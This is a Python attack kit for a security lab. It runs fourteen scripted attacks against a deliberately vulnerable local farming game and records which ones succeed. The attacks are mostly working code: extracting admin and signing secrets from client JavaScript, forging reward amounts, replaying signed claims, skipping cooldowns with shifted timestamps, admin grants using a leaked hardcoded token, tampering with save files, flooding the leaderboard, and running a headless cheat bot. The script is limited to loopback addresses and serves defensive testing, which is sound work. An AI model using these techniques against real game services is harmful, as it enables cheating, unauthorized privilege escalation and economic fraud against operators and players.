#!/usr/bin/env python3
"""Game-specific attack kit (red-team scripts) for Cloud Ranch — game-security-lab.

Deterministic attacker playbook that complements the LLM/scan agents (Cairn, pentest-ai):
  recon (client JS reverse -> secrets + protocol map), client-authoritative reward,
  replay, client time travel, leaked-secret admin grant, local save tamper, /debug leak,
  batch claim + burst, leaderboard spoof, headless bot ("外挂/私服客户端" protocol replay),
  signature tamper / stale ts / nonce reuse, canary probe, enforcement probe, lab-plane probe.

Only talks to the given 127.0.0.1 base URL (never uses the operator lab token).
Writes  <out>/steps.json  <out>/summary.json  <out>/attack.log
and exits 0 (informational; success flags say what the attacker achieved).

  python3 game-security-lab/tools/game_attack.py --round r1 \
      --base-url http://127.0.0.1:8792 --out game-security-lab/rounds/r1/game_attack
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import http.client
import json
import re
import time
import urllib.parse
from pathlib import Path


def _short(text: str, n: int = 160) -> str:
    text = (text or "").replace("\n", " ").strip()
    return text if len(text) <= n else text[:n] + "…"


class Attacker:
    def __init__(self, base_url: str):
        u = urllib.parse.urlparse(base_url)
        if u.hostname not in ("127.0.0.1", "localhost", "::1"):
            raise SystemExit(f"refusing non-loopback base-url: {base_url}")
        self.host = u.hostname
        self.port = u.port or 80
        self.steps: list[dict] = []
        self.attack = ""

    def begin(self, attack: str):
        self.attack = attack

    def req(self, method: str, path: str, body=None, cookie=None, headers=None, note: str = ""):
        conn = http.client.HTTPConnection(self.host, self.port, timeout=8)
        h = dict(headers or {})
        if cookie:
            h["Cookie"] = cookie
        data = None
        if body is not None:
            if isinstance(body, (dict, list)):
                data = json.dumps(body, ensure_ascii=False).encode("utf-8")
                h.setdefault("Content-Type", "application/json")
            elif isinstance(body, str):
                data = body.encode("utf-8")
            else:
                data = body
        try:
            conn.request(method, path, body=data, headers=h)
            r = conn.getresponse()
            raw = r.read()
            hdrs = {k.lower(): v for k, v in r.getheaders()}
            text = raw.decode("utf-8", "replace")
            self.steps.append({
                "attack": self.attack, "note": note, "method": method, "path": path,
                "status": r.status, "response": _short(text, 220),
            })
            return r.status, hdrs, text
        finally:
            conn.close()

    def jreq(self, method: str, path: str, body=None, cookie=None, headers=None, note: str = ""):
        s, h, b = self.req(method, path, body, cookie, headers, note)
        try:
            j = json.loads(b)
        except Exception:
            j = None
        return s, h, j, b

    # ---- session helpers (attacker style: raw HTTP, no browser) ----
    def guest(self) -> dict:
        s, h, j, b = self.jreq("POST", "/api/login", {"guest": True}, note="guest login (raw HTTP, no browser)")
        cookie = (h.get("set-cookie") or "").split(";")[0]
        return {"cookie": cookie, "user": (j or {}).get("user"), "key": (j or {}).get("session_key"), "status": s}

    def state(self, g: dict) -> dict:
        s, _, j, b = self.jreq("GET", "/api/state", cookie=g["cookie"], note="read state")
        return j or {"_status": s, "_body": _short(b, 100)}

    def nonce(self, g: dict) -> str:
        s, _, j, _ = self.jreq("GET", "/api/nonce", cookie=g["cookie"], note="get single-use nonce")
        return (j or {}).get("nonce", "")

    def sign(self, g: dict, path: str, core: dict, ts=None) -> dict:
        """Build a legitimately signed body (how the real client would) — attacker also has session_key."""
        n = self.nonce(g)
        ts_i = int(ts if ts is not None else time.time())
        core_json = json.dumps(core, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
        canonical = f"POST|{path}|{n}|{ts_i}|{core_json}"
        sig = hmac.new(g["key"].encode(), canonical.encode(), hashlib.sha256).hexdigest()
        body = dict(core)
        body.update({"nonce": n, "ts": ts_i, "sig": sig})
        return body

    def claim(self, g: dict, kind: str, amount: int | None = None, ts=None, note: str = ""):
        """Send a harvest claim: plain body on v0, or the legitimate signed body (with optional tampered fields)."""
        now = time.time()
        if g.get("key"):
            core = {"kind": kind}
            if amount is not None:
                core["amount"] = amount
            body = self.sign(g, "/api/claim", core, ts=ts)
        else:
            body = {"kind": kind, "amount": amount if amount is not None else (10 if kind == "coins" else 1),
                    "ts": ts if ts is not None else now}
        return self.jreq("POST", "/api/claim", body, cookie=g["cookie"], note=note)


def run(base_url: str) -> dict:
    a = Attacker(base_url)
    results: list[dict] = []
    extra: dict = {}

    def record(aid: str, name: str, success, note: str):
        results.append({"id": aid, "name": name, "success": success, "note": note})

    # ---- recon: reverse the client JS / robots / debug ----
    a.begin("recon")
    s, _, _, html = a.jreq("GET", "/", note="fetch game page")
    s, _, _, robots = a.jreq("GET", "/robots.txt", note="fetch robots.txt")
    s, _, _, js = a.jreq("GET", "/static/app.js", note="fetch client JS (reverse engineering)")
    s, _, _, health = a.jreq("GET", "/health", note="probe /health")
    sd, _, _, debug = a.jreq("GET", "/debug", note="probe /debug")
    endpoints = sorted(set(
        re.findall(r'api\(\s*"(?:GET|POST)"\s*,\s*"(/[a-z/]+)"', js)
        + re.findall(r'signedPost\(\s*"(/api/[a-z/]+)"', js)
    ))
    secrets = re.findall(r"cr_(?:live_sign|admin)_[0-9a-f]+", js)
    config_keys = re.findall(r"([A-Z_]+)\s*:\s*\"(cr_[^\"]+)\"", js)
    extra["recon"] = {
        "endpoints_from_client": endpoints,
        "js_secrets_found": secrets,
        "config_constants": [k for k, _ in config_keys],
        "robots": robots.strip(),
        "debug_status": sd,
        "debug": _short(debug, 400),
        "health": _short(health, 120),
    }
    record("recon", "客户端 JS 逆向 + 端点测绘",
           True if (endpoints or secrets or sd == 200) else False,
           f"endpoints={len(endpoints)} secrets_in_js={len(secrets)} /debug={sd} robots={_short(robots, 60)}")

    # ---- A1 client-authored reward ----
    a.begin("A1_claim_amount")
    g = a.guest()
    s0 = a.state(g).get("coins")
    s, _, j, b = a.claim(g, "coins", amount=999999, note="POST /api/claim amount=999999")
    s1 = a.state(g).get("coins")
    ok_a1 = s == 200 and isinstance(s1, int) and (s1 - s0) >= 100000
    record("A1", "客户端自报奖励金额 (amount=999999)", ok_a1,
           f"POST /api/claim amount=999999 -> {s}; coins {s0} -> {s1} (+{s1 - s0 if isinstance(s1, int) else '?'})")
    if not ok_a1 and g.get("key"):
        a.claim(g, "coins", amount=999999, note="signed request with tampered amount (server must ignore/flag)")

    # ---- A2 task claim replay ----
    a.begin("A2_task_replay")
    g = a.guest()
    s0 = a.state(g).get("coins")
    if g.get("key"):
        body = a.sign(g, "/api/task/claim", {"task": "daily_harvest"})
        r1 = a.jreq("POST", "/api/task/claim", body, cookie=g["cookie"], note="signed task claim")
        r2 = a.jreq("POST", "/api/task/claim", body, cookie=g["cookie"], note="replay identical signed body")
        r3 = a.jreq("POST", "/api/task/claim", body, cookie=g["cookie"], note="replay #2")
        s2 = a.state(g).get("coins")
        ok_a2 = r1[0] == 200 and r2[0] == 200 and (s2 - s0) >= 100
        note = f"signed task claim -> {r1[0]}; replay -> {r2[0]} {_short(r2[3], 60)}; replay2 -> {r3[0]}; coins {s0} -> {s2}"
    else:
        r1 = a.jreq("POST", "/api/task/claim", {"task": "daily_harvest"}, cookie=g["cookie"], note="task claim #1")
        r2 = a.jreq("POST", "/api/task/claim", {"task": "daily_harvest"}, cookie=g["cookie"], note="replay #1")
        r3 = a.jreq("POST", "/api/task/claim", {"task": "daily_harvest"}, cookie=g["cookie"], note="replay #2")
        s2 = a.state(g).get("coins")
        ok_a2 = r1[0] == 200 and r2[0] == 200 and r3[0] == 200 and (s2 - s0) >= 150
        note = f"unsigned task claim x3 -> {r1[0]}/{r2[0]}/{r3[0]}; coins {s0} -> {s2} (+{s2 - s0})"
    record("A2", "任务领取重放 (无 nonce/签名)", ok_a2, note)

    # ---- A3 client time travel ----
    a.begin("A3_time_travel")
    g = a.guest()
    now = time.time()
    r1 = a.claim(g, "coins", note="claim ts=now")
    r2 = a.claim(g, "coins", ts=now + 3600, note="claim ts=now+3600 (cooldown skip)")
    s2 = a.state(g).get("coins")
    ok_a3 = r1[0] == 200 and r2[0] == 200 and isinstance(s2, int) and s2 >= 70
    record("A3", "客户端时间穿越绕冷却 (ts+3600)", ok_a3,
           f"claim ts=now -> {r1[0]}; claim ts=now+3600 -> {r2[0]} {_short(r2[3], 60)}; coins 50 -> {s2}")

    # ---- A4 leaked JS secret -> admin grant ----
    a.begin("A4_js_secret_admin")
    g = a.guest()
    admin_tok = next((t for t in secrets if t.startswith("cr_admin_")), None)
    if admin_tok:
        r = a.jreq("POST", "/api/admin/grant", {"username": g["user"], "coins": 500000},
                   headers={"X-Admin-Token": admin_tok}, note="use admin token leaked from app.js")
        st = a.state(g)
        ok_a4 = r[0] == 200 and st.get("coins", 0) >= 500000
        note = f"admin_token from app.js -> POST /api/admin/grant -> {r[0]}; coins 50 -> {st.get('coins')}"
    else:
        r = a.jreq("POST", "/api/admin/grant", {"username": g["user"], "coins": 500000}, cookie=g["cookie"],
                   note="try admin grant as guest (no secret in JS)")
        r2 = a.jreq("POST", "/api/admin/grant", {"username": g["user"], "coins": 500000},
                    headers={"X-Admin-Token": "cr_admin_7d1e9b3a5c2f"}, note="static old token from v0")
        st = a.state(g)
        ok_a4 = r[0] == 200 and st.get("coins", 0) >= 500000
        note = f"no secret in app.js; guest grant -> {r[0]}; old static X-Admin-Token -> {r2[0]}; coins={st.get('coins')}"
    record("A4", "客户端 JS 明文密钥 → 伪造 admin 发放", ok_a4, note)

    # ---- A5 local save tamper ----
    a.begin("A5_save_import")
    g = a.guest()
    payload = {"coins": 777777, "gems": 7777, "level": 99, "inventory": ["golden_cow"], "checksum": "forged-by-attacker"}
    r = a.jreq("POST", "/api/save/import", payload, cookie=g["cookie"], note="import tampered local save")
    st = a.state(g)
    ok_a5 = r[0] == 200 and (st.get("coins") == 777777 or st.get("level") == 99)
    record("A5", "本地存档明文篡改 (import coins=777777 level=99)", ok_a5,
           f"POST /api/save/import -> {r[0]} {_short(r[3], 70)}; state coins={st.get('coins')} level={st.get('level')}")

    # ---- A6 /debug ----
    a.begin("A6_debug_dump")
    sd, _, dbg, _ = a.jreq("GET", "/debug", note="GET /debug")
    dbg = dbg if isinstance(dbg, dict) else {}
    ok_a6 = sd == 200 and ("CR{DEBUG_LEAK}" in dbg or "secret_key" in dbg)
    record("A6", "/debug 信息泄露", ok_a6,
           f"GET /debug -> {sd} keys={sorted(dbg.keys())[:8] if dbg else None}")

    # ---- A7 batch claim + burst ----
    a.begin("A7_batch_burst")
    g = a.guest()
    now = time.time()
    items = [{"kind": "coins", "amount": 10, "ts": now + 61 * (i + 1)} for i in range(30)]
    r = a.jreq("POST", "/api/claim/batch", {"items": items}, cookie=g["cookie"], note="batch claim 30 items")
    st = a.state(g)
    batch_ok = r[0] == 200 and st.get("coins", 0) >= 350
    n429 = 0
    if not batch_ok:
        codes = []
        for _ in range(60):
            s, _, _, _ = a.jreq("GET", "/api/state", cookie=g["cookie"], note="burst GET /api/state")
            codes.append(s)
        n429 = codes.count(429)
        extra["burst_codes"] = {str(c): codes.count(c) for c in sorted(set(codes))}
    ok_a7 = batch_ok or (n429 == 0 and "burst_codes" in extra)
    record("A7", "批量领取 / 无限速刷资源", ok_a7,
           f"batch 30 items -> {r[0]} coins 50->{st.get('coins')}; burst 60 -> 429 count={n429}")

    # ---- A8 leaderboard spoof ----
    a.begin("A8_leaderboard_spoof")
    g = a.guest()
    r = a.jreq("POST", "/api/leaderboard", {"name": "hacker", "score": 999999}, cookie=g["cookie"], note="post fake score")
    s, _, lb, _ = a.jreq("GET", "/api/leaderboard", note="check leaderboard")
    lb = lb if isinstance(lb, dict) else {}
    entries = (lb or {}).get("entries", [])
    top = entries[0] if entries else {}
    ok_a8 = r[0] == 200 and top.get("score") == 999999
    record("A8", "排行榜成绩自报 (score=999999)", ok_a8,
           f"POST /api/leaderboard -> {r[0]}; top = {top.get('name')} {top.get('score')}")

    # ---- A9 headless bot: protocol replay without the game UI ----
    a.begin("A9_headless_bot")
    g = a.guest()
    s0 = a.state(g).get("coins")
    codes = []
    for i in range(12):
        ts = time.time() + 61 * i
        s, _, j, _ = a.claim(g, "coins", ts=ts, note=f"bot harvest #{i + 1}")
        codes.append(s)
    s1 = a.state(g).get("coins")
    accepted = codes.count(200)
    ok_a9 = accepted >= 10
    record("A9", "无头脚本外挂（协议直调 12 连收）", ok_a9,
           f"12 harvest attempts -> accepted={accepted} codes={ {c: codes.count(c) for c in sorted(set(codes))} }; coins {s0} -> {s1}")

    # ---- A10 signature / time-window / nonce tampering ----
    a.begin("A10_sig_tamper")
    g = a.guest()
    if g.get("key"):
        # 1) valid signed claim
        valid = a.sign(g, "/api/claim", {"kind": "coins"})
        r_ok = a.jreq("POST", "/api/claim", valid, cookie=g["cookie"], note="valid signed claim")
        # 2) tamper body after signing
        tampered = a.sign(g, "/api/claim", {"kind": "coins"})
        tampered["kind"] = "gems"
        r_bad = a.jreq("POST", "/api/claim", tampered, cookie=g["cookie"], note="tampered body after signing")
        # 3) stale timestamp
        g2 = a.guest()
        stale = a.sign(g2, "/api/claim", {"kind": "coins"}, ts=time.time() - 3600)
        r_stale = a.jreq("POST", "/api/claim", stale, cookie=g2["cookie"], note="stale ts=now-3600")
        # 4) nonce reuse (same signed body twice)
        g3 = a.guest()
        reuse = a.sign(g3, "/api/claim", {"kind": "coins"})
        r_u1 = a.jreq("POST", "/api/claim", reuse, cookie=g3["cookie"], note="fresh nonce #1")
        r_u2 = a.jreq("POST", "/api/claim", reuse, cookie=g3["cookie"], note="reuse same nonce")
        ok_a10 = (r_ok[0] == 200 and r_bad[0] in (400, 401, 403, 409) and r_stale[0] in (400, 401, 403)
                  and r_u1[0] == 200 and r_u2[0] in (400, 409))
        record("A10", "签名/时间窗/nonce 篡改探测", ok_a10,
               f"valid={r_ok[0]}; tampered-body={r_bad[0]}; stale-ts={r_stale[0]}; nonce-reuse 1st={r_u1[0]} 2nd={r_u2[0]}")
    else:
        g2 = a.guest()
        body = {"kind": "coins", "amount": 10, "ts": time.time(), "sig": "deadbeef-forged"}
        r = a.jreq("POST", "/api/claim", body, cookie=g2["cookie"], note="forged sig on v0")
        ok_a10 = r[0] == 200
        record("A10", "签名/时间窗/nonce 篡改探测", ok_a10, f"forged sig accepted -> {r[0]} (v0 never verifies)")

    # ---- A11 canary / decoy probe ----
    a.begin("A11_canary_probe")
    canary_paths = re.findall(r"/canary/[0-9a-f]+", robots)
    probes = canary_paths[:1] + ["/api/admin/backup", "/backup.tar.gz", "/canary/test"]
    seen = []
    decoy_hit = False
    for p in probes:
        s, _, _b = a.req("GET", p, note=f"probe decoy {p}")
        seen.append(f"{p}->{s}")
        if s == 200:
            decoy_hit = True
    extra["canary_probe"] = {"paths": probes, "results": seen, "robots": robots.strip()}
    record("A11", "蜜签/诱饵探测 (robots/canary/backup)", decoy_hit,
           f"probed {len(probes)} decoy paths: {', '.join(seen)}")

    # ---- A12 enforcement probe: detected cheat -> banned / progress reset? ----
    a.begin("A12_enforcement_probe")
    g = a.guest()
    before = a.state(g)
    for i in range(3):
        a.claim(g, "coins", amount=999999, note=f"tampered claim #{i + 1}")
    after = a.state(g)
    nxt = a.claim(g, "coins", amount=10, note="claim after 3 tampered requests")
    record("A12", "违规后果探测（3 次篡改后是否熔断/自毁）",
           bool(after.get("banned")) or nxt[0] == 403,
           f"banned={after.get('banned')} coins {before.get('coins')}->{after.get('coins')} "
           f"level={after.get('level')} next_claim->{nxt[0]} {_short(nxt[3], 50)}")

    # ---- A13 operator plane probe (no token) ----
    a.begin("A13_lab_plane_probe")
    s1, _, _, _ = a.jreq("GET", "/_lab/audit", note="GET /_lab/audit without token")
    s2, _, _, _ = a.jreq("GET", "/_lab/config", headers={"X-Lab-Token": "guess-123"}, note="GET /_lab/config with guessed token")
    s3, _, _, _ = a.jreq("POST", "/_lab/reset", {}, note="POST /_lab/reset without token")
    record("A13", "控制面探测 (/_lab/* 无 token)", (s1 == 200 or s2 == 200 or s3 == 200),
           f"audit={s1} config(guess)={s2} reset={s3}")

    # ---- A14 admin grant as guest ----
    a.begin("A14_admin_probe")
    g = a.guest()
    r = a.jreq("POST", "/api/admin/grant", {"username": g["user"], "coins": 500000}, cookie=g["cookie"], note="admin grant as guest")
    st = a.state(g)
    ok_a14 = r[0] == 200 and st.get("coins", 0) >= 500000
    record("A14", "管理接口越权 (guest → /api/admin/grant)", ok_a14,
           f"POST /api/admin/grant as guest -> {r[0]} {_short(r[3], 60)}; coins={st.get('coins')}")

    summary = {
        "base_url": base_url,
        "finished_at": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "attacks": results,
        "succeeded": [r["id"] for r in results if r["success"] is True],
        "blocked": [r["id"] for r in results if r["success"] is False],
        "extra": extra,
    }
    return {"steps": a.steps, "summary": summary}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--round", default="r1")
    ap.add_argument("--base-url", default="http://127.0.0.1:8792")
    ap.add_argument("--out", required=True)
    args = ap.parse_args()
    out = Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    data = run(args.base_url)
    (out / "steps.json").write_text(json.dumps(data["steps"], ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    (out / "summary.json").write_text(json.dumps(data["summary"], ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    lines = [f"# Cloud Ranch game attack kit — round {args.round} — {args.base_url} — {data['summary']['finished_at']}"]
    cur = None
    for st in data["steps"]:
        if st["attack"] != cur:
            cur = st["attack"]
            lines.append(f"\n## {cur}")
        lines.append(f"  {st['method']} {st['path']} -> {st['status']}  {st['note']}  | resp: {st['response'][:120]}")
    lines.append("\n## summary")
    for r in data["summary"]["attacks"]:
        mark = {True: "SUCCESS", False: "blocked", None: "info"}[r["success"]]
        lines.append(f"  [{mark:7}] {r['id']} {r['name']} — {r['note']}")
    (out / "attack.log").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print(f"== game_attack {args.round}: succeeded={data['summary']['succeeded']} blocked={data['summary']['blocked']}")
    for r in data["summary"]["attacks"]:
        mark = {True: "SUCCESS", False: "blocked"}.get(r["success"], "info")
        print(f"  [{mark:7}] {r['id']} {r['name']} — {r['note']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
